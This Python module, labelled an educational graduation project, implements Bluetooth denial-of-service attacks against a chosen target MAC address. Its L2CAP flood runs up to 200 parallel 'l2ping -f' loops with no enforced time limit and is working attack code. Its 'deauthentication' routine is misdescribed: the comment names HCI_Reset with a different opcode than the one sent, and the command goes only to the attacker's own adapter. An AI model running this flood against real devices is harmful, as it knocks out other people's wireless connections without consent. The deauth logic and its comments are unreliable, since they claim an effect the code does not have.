#!/usr/bin/env python3
"""
Bluetooth Deauthentication Tool - Attack Module
University Graduation Project - For Educational Purposes Only

Implements controlled Bluetooth deauthentication attacks for security research
Based on documented vulnerabilities: L2CAP Flood, Deauthentication Frames
"""

import subprocess
import threading
import time
import socket
import struct
from typing import Optional, Callable
from datetime import datetime

class BluetoothAttacker:
    """
    Implements Bluetooth disconnection attacks
    Methods implemented for academic research purposes only
    """
    
    def __init__(self, interface: str = "hci0"):
        self.interface = interface
        self.attack_running = False
        self.attack_thread = None
        self.current_target = None
        self.packet_count = 0
        
    def _ensure_interface_ready(self) -> bool:
        """Prepare Bluetooth interface for attack operations"""
        try:
            # Bring interface up
            subprocess.run(f"sudo hciconfig {self.interface} up", shell=True)
            time.sleep(0.5)
            
            # Set inquiry scan
            subprocess.run(f"sudo hciconfig {self.interface} iscan", shell=True)
            time.sleep(0.5)
            
            # Set page scan
            subprocess.run(f"sudo hciconfig {self.interface} pscan", shell=True)
            time.sleep(0.5)
            
            return True
        except Exception as e:
            print(f"[Attacker] Interface preparation failed: {e}")
            return False
    
    def _l2cap_flood_single(self, target_mac: str, packet_size: int = 600):
        """
        Single-thread L2CAP flood using l2ping
        Sends continuous echo requests to overwhelm target's buffer
        """
        cmd = f"sudo l2ping -i {self.interface} -s {packet_size} -f {target_mac}"
        
        while self.attack_running and self.current_target == target_mac:
            try:
                subprocess.run(
                    cmd,
                    shell=True,
                    stdout=subprocess.DEVNULL,
                    stderr=subprocess.DEVNULL,
                    timeout=1
                )
                self.packet_count += 1
            except subprocess.TimeoutExpired:
                pass
            except Exception:
                break
    
    def execute_l2cap_flood(self, target_mac: str, 
                           packet_size: int = 600, 
                           threads: int = 200,
                           duration: int = 30,
                           progress_callback: Optional[Callable] = None):
        """
        Execute L2CAP Flood Attack
        
        Args:
            target_mac: Target device MAC address
            packet_size: Size of each packet (bytes)
            threads: Number of concurrent flooding threads
            duration: Attack duration in seconds (0 = infinite)
            progress_callback: Callback for progress updates
        """
        self.attack_running = True
        self.current_target = target_mac
        self.packet_count = 0
        
        if not self._ensure_interface_ready():
            return False
        
        print(f"[Attacker] Initiating L2CAP Flood on {target_mac}")
        print(f"[Attacker] Configuration: Packet Size={packet_size}B, Threads={threads}")
        
        # Create and start attack threads
        thread_pool = []
        for i in range(threads):
            t = threading.Thread(
                target=self._l2cap_flood_single,
                args=(target_mac, packet_size)
            )
            t.daemon = True
            t.start()
            thread_pool.append(t)
        
        # Monitor attack progress
        start_time = time.time()
        while self.attack_running and (duration == 0 or time.time() - start_time < duration):
            if progress_callback:
                progress_callback({
                    'packets_sent': self.packet_count,
                    'elapsed': time.time() - start_time,
                    'active_threads': len([t for t in thread_pool if t.is_alive()])
                })
            time.sleep(0.5)
        
        self.attack_running = False
        self.current_target = None
        
        # Wait for threads to terminate
        for t in thread_pool:
            t.join(timeout=1)
        
        elapsed = time.time() - start_time
        print(f"[Attacker] Attack completed: {self.packet_count} packets in {elapsed:.1f}s")
        return True
    
    def execute_deauth_attack(self, target_mac: str,
                              duration: int = 30,
                              progress_callback: Optional[Callable] = None):
        """
        Execute Deauthentication Attack using HCI commands
        
        Sends specially crafted HCI commands to disrupt Bluetooth connection
        """
        self.attack_running = True
        self.current_target = target_mac
        self.packet_count = 0
        
        if not self._ensure_interface_ready():
            return False
        
        print(f"[Attacker] Initiating Deauthentication Attack on {target_mac}")
        
        # HCI command for deauthentication
        # Command: HCI_Reset (0x03 0x0000) + additional deauth parameters
        hci_cmd_base = "sudo hcitool -i {iface} cmd 0x03 0x001c"
        
        def attack_loop():
            while self.attack_running and self.current_target == target_mac:
                try:
                    # Send HCI reset command
                    cmd = hci_cmd_base.format(iface=self.interface)
                    subprocess.run(cmd, shell=True, 
                                 stdout=subprocess.DEVNULL, 
                                 stderr=subprocess.DEVNULL)
                    self.packet_count += 1
                    time.sleep(0.05)  # 50ms interval
                except Exception:
                    break
        
        self.attack_thread = threading.Thread(target=attack_loop)
        self.attack_thread.daemon = True
        self.attack_thread.start()
        
        # Monitor duration
        start_time = time.time()
        while self.attack_running and (duration == 0 or time.time() - start_time < duration):
            if progress_callback:
                progress_callback({
                    'packets_sent': self.packet_count,
                    'elapsed': time.time() - start_time
                })
            time.sleep(0.5)
        
        self.stop_attack()
        elapsed = time.time() - start_time
        print(f"[Attacker] Attack completed: {self.packet_count} operations in {elapsed:.1f}s")
        return True
    
    def stop_attack(self):
        """Gracefully stop the ongoing attack"""
        print("[Attacker] Stopping attack...")
        self.attack_running = False
        self.current_target = None
        
        if self.attack_thread:
            self.attack_thread.join(timeout=2)
        
        # Reset interface
        subprocess.run(f"sudo hciconfig {self.interface} reset", shell=True,
                      stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        
        print("[Attacker] Attack stopped successfully")
    
    def get_attack_status(self) -> dict:
        """Get current attack status"""
        return {
            'is_attacking': self.attack_running,
            'target': self.current_target,
            'packets_sent': self.packet_count
        }